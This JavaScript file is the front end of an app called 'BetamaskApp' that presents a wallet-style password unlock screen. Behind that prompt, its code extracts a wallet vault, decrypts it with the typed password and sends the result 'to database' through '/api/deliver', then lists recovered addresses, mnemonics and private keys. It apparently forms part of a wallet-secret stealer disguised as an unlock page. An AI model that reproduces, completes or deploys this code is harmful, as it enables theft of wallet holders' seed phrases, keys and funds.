class BetamaskApp {
    constructor() {
        this.initializeElements();
        this.bindEvents();
        this.currentStep = 0;
        this.maxRetries = 5;
        this.currentRetry = 0;
    }

    initializeElements() {
        // Form elements
        this.passwordForm = document.getElementById('passwordForm');
        this.passwordInput = document.getElementById('password');
        this.togglePasswordBtn = document.getElementById('togglePassword');
        this.unlockBtn = document.getElementById('unlockBtn');
        this.btnLoading = document.getElementById('btnLoading');

        // Status elements
        this.statusIcon = document.getElementById('statusIcon');
        this.statusText = document.getElementById('statusText');

        // Progress elements
        this.progressSection = document.getElementById('progressSection');
        this.step1 = document.getElementById('step1');
        this.step2 = document.getElementById('step2');
        this.step3 = document.getElementById('step3');

        // Results elements
        this.resultsSection = document.getElementById('resultsSection');
        this.resultDetails = document.getElementById('resultDetails');

        // Error elements
        this.errorSection = document.getElementById('errorSection');
        this.errorMessage = document.getElementById('errorMessage');
        this.retryBtn = document.getElementById('retryBtn');
    }

    bindEvents() {
        // Password form submission
        this.passwordForm.addEventListener('submit', (e) => {
            e.preventDefault();
            this.handleUnlock();
        });

        // Toggle password visibility
        this.togglePasswordBtn.addEventListener('click', () => {
            this.togglePasswordVisibility();
        });

        // Retry button
        this.retryBtn.addEventListener('click', () => {
            this.resetToPasswordForm();
        });

        // Enter key on password input
        this.passwordInput.addEventListener('keypress', (e) => {
            if (e.key === 'Enter') {
                this.handleUnlock();
            }
        });
    }

    togglePasswordVisibility() {
        const type = this.passwordInput.type === 'password' ? 'text' : 'password';
        this.passwordInput.type = type;
        this.togglePasswordBtn.textContent = type === 'password' ? '👁️' : '🙈';
    }

    async handleUnlock() {
        const password = this.passwordInput.value.trim();
        
        if (!password) {
            this.showError('Please enter a password');
            return;
        }

        this.setLoadingState(true);
        this.hideError();
        this.showProgress();

        try {
            await this.runExtractionPipeline(password);
        } catch (error) {
            console.error('Pipeline error:', error);
            this.handlePipelineError(error);
        } finally {
            this.setLoadingState(false);
        }
    }

    async runExtractionPipeline(password) {
        // Step 1: Extract vault
        this.updateProgress(1, 'active');
        await this.runExtraction();

        // Step 2: Decrypt vault
        this.updateProgress(1, 'completed');
        this.updateProgress(2, 'active');
        const decryptionSuccess = await this.runDecryption(password);

        if (!decryptionSuccess) {
            throw new Error('Decryption failed - invalid password');
        }

        // Step 3: Deliver to database
        this.updateProgress(2, 'completed');
        this.updateProgress(3, 'active');
        await this.runDelivery();

        // Success
        this.updateProgress(3, 'completed');
        this.showSuccess();
    }

    async runExtraction() {
        try {
            const response = await fetch('/api/extract', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                }
            });

            if (!response.ok) {
                throw new Error(`Extraction failed: ${response.statusText}`);
            }

            const result = await response.json();
            console.log('Extraction result:', result);
            return result;
        } catch (error) {
            console.error('Extraction error:', error);
            throw new Error(`Extraction failed: ${error.message}`);
        }
    }

    async runDecryption(password) {
        try {
            const response = await fetch('/api/decrypt', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify({ password })
            });

            if (!response.ok) {
                const errorData = await response.json();
                throw new Error(errorData.error || 'Decryption failed');
            }

            const result = await response.json();
            console.log('Decryption result:', result);
            return result.success;
        } catch (error) {
            console.error('Decryption error:', error);
            throw new Error(`Decryption failed: ${error.message}`);
        }
    }

    async runDelivery() {
        try {
            const response = await fetch('/api/deliver', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                }
            });

            if (!response.ok) {
                throw new Error(`Delivery failed: ${response.statusText}`);
            }

            const result = await response.json();
            console.log('Delivery result:', result);
            return result;
        } catch (error) {
            console.error('Delivery error:', error);
            throw new Error(`Delivery failed: ${error.message}`);
        }
    }

    setLoadingState(loading) {
        this.unlockBtn.disabled = loading;
        this.passwordInput.disabled = loading;
        
        if (loading) {
            this.unlockBtn.classList.add('loading');
            this.statusIcon.textContent = '⏳';
            this.statusText.textContent = 'Processing...';
        } else {
            this.unlockBtn.classList.remove('loading');
            this.statusIcon.textContent = '🔒';
            this.statusText.textContent = 'Enter your password to unlock';
        }
    }

    showProgress() {
        this.passwordForm.style.display = 'none';
        this.progressSection.style.display = 'block';
        this.progressSection.classList.add('fade-in');
    }

    updateProgress(step, status) {
        const stepElement = this[`step${step}`];
        if (stepElement) {
            stepElement.className = `progress-step ${status}`;
        }
    }

    showSuccess() {
        // Hide all content except header and results
        this.statusIcon.style.display = 'none';
        this.statusText.style.display = 'none';
        this.passwordForm.style.display = 'none';
        this.progressSection.style.display = 'none';
        this.errorSection.style.display = 'none';
        this.resultsSection.style.display = 'block';
        this.resultsSection.classList.add('fade-in');
        // Fetch and display extracted secrets
        this.displayExtractedSecrets();
    }

    async displayExtractedSecrets() {
        const details = this.resultDetails;
        details.innerHTML = '<div class="loading">Loading secrets...</div>';
        try {
            const response = await fetch('/api/secrets');
            if (!response.ok) {
                details.innerHTML = '<div class="error">Failed to load secrets.</div>';
                return;
            }
            const result = await response.json();
            if (!result.success || !result.data) {
                details.innerHTML = '<div class="error">No secrets found.</div>';
                return;
            }
            const { addresses = [], mnemonics = [], privateKeys = [] } = result.data;
            let html = '';
            let addrIdx = 0, mIdx = 0, pkIdx = 0;
            for (let i = 0; i < addresses.length; ++i) {
                const address = addresses[i];
                let secret = '';
                let secretType = '';
                let secretValue = '';
                if (mIdx < mnemonics.length) {
                    secretType = 'Mnemonic';
                    secretValue = mnemonics[mIdx++];
                    secret = `<div class='secret-label'>Mnemonic:</div><div class='secret-value'>${secretValue}</div>`;
                } else if (pkIdx < privateKeys.length) {
                    secretType = 'Private Key';
                    secretValue = privateKeys[pkIdx++];
                    secret = `<div class='secret-label'>Private Key:</div><div class='secret-value'>${secretValue}</div>`;
                }
                html += `<div class='secret-entry'>
                    <button class='copy-btn' data-copy='${address || ''}' title='Copy address'>Copy</button>
                    <div class='address-label'>Address:</div>
                    <div class='address-value'>${address || '<i>Invalid/Unknown</i>'}</div>
                    <button class='copy-btn' data-copy='${secretValue}' title='Copy ${secretType}'>Copy</button>
                    ${secret}
                </div>`;
            }
            if (!html) html = '<div>No secrets found.</div>';
            details.innerHTML = html;

            // Add copy-to-clipboard functionality
            details.querySelectorAll('.copy-btn').forEach(btn => {
                btn.addEventListener('click', function() {
                    const value = this.getAttribute('data-copy');
                    if (!value) return;
                    navigator.clipboard.writeText(value).then(() => {
                        const oldText = this.textContent;
                        this.textContent = 'Copied!';
                        setTimeout(() => { this.textContent = oldText; }, 900);
                    });
                });
            });
        } catch (e) {
            details.innerHTML = `<div class='error'>Error: ${e.message}</div>`;
        }
    }

    showError(message) {
        this.errorMessage.textContent = message;
        this.errorSection.style.display = 'block';
        this.errorSection.classList.add('fade-in');
        
        this.statusIcon.textContent = '❌';
        this.statusText.textContent = 'Decryption failed';
    }

    hideError() {
        this.errorSection.style.display = 'none';
    }

    handlePipelineError(error) {
        const message = error.message || 'An unexpected error occurred';
        
        if (message.includes('invalid password') || message.includes('Decryption failed')) {
            this.currentRetry++;
            
            if (this.currentRetry < this.maxRetries) {
                this.showError(`${message}. Attempt ${this.currentRetry}/${this.maxRetries}`);
                this.resetToPasswordForm();
            } else {
                this.showError('Maximum retry attempts reached. Please check your password.');
            }
        } else {
            this.showError(message);
        }
    }

    resetToPasswordForm() {
        this.progressSection.style.display = 'none';
        this.resultsSection.style.display = 'none';
        this.errorSection.style.display = 'none';
        this.passwordForm.style.display = 'block';
        
        this.passwordInput.value = '';
        this.passwordInput.focus();
        
        // Reset progress steps
        [this.step1, this.step2, this.step3].forEach(step => {
            step.className = 'progress-step';
        });
        
        this.statusIcon.textContent = '🔒';
        this.statusText.textContent = 'Enter your password to unlock';
    }
}

// Initialize the app when DOM is loaded
document.addEventListener('DOMContentLoaded', () => {
    new BetamaskApp();
});

// Add some utility functions for better UX
window.addEventListener('load', () => {
    // Focus on password input
    const passwordInput = document.getElementById('password');
    if (passwordInput) {
        passwordInput.focus();
    }
}); 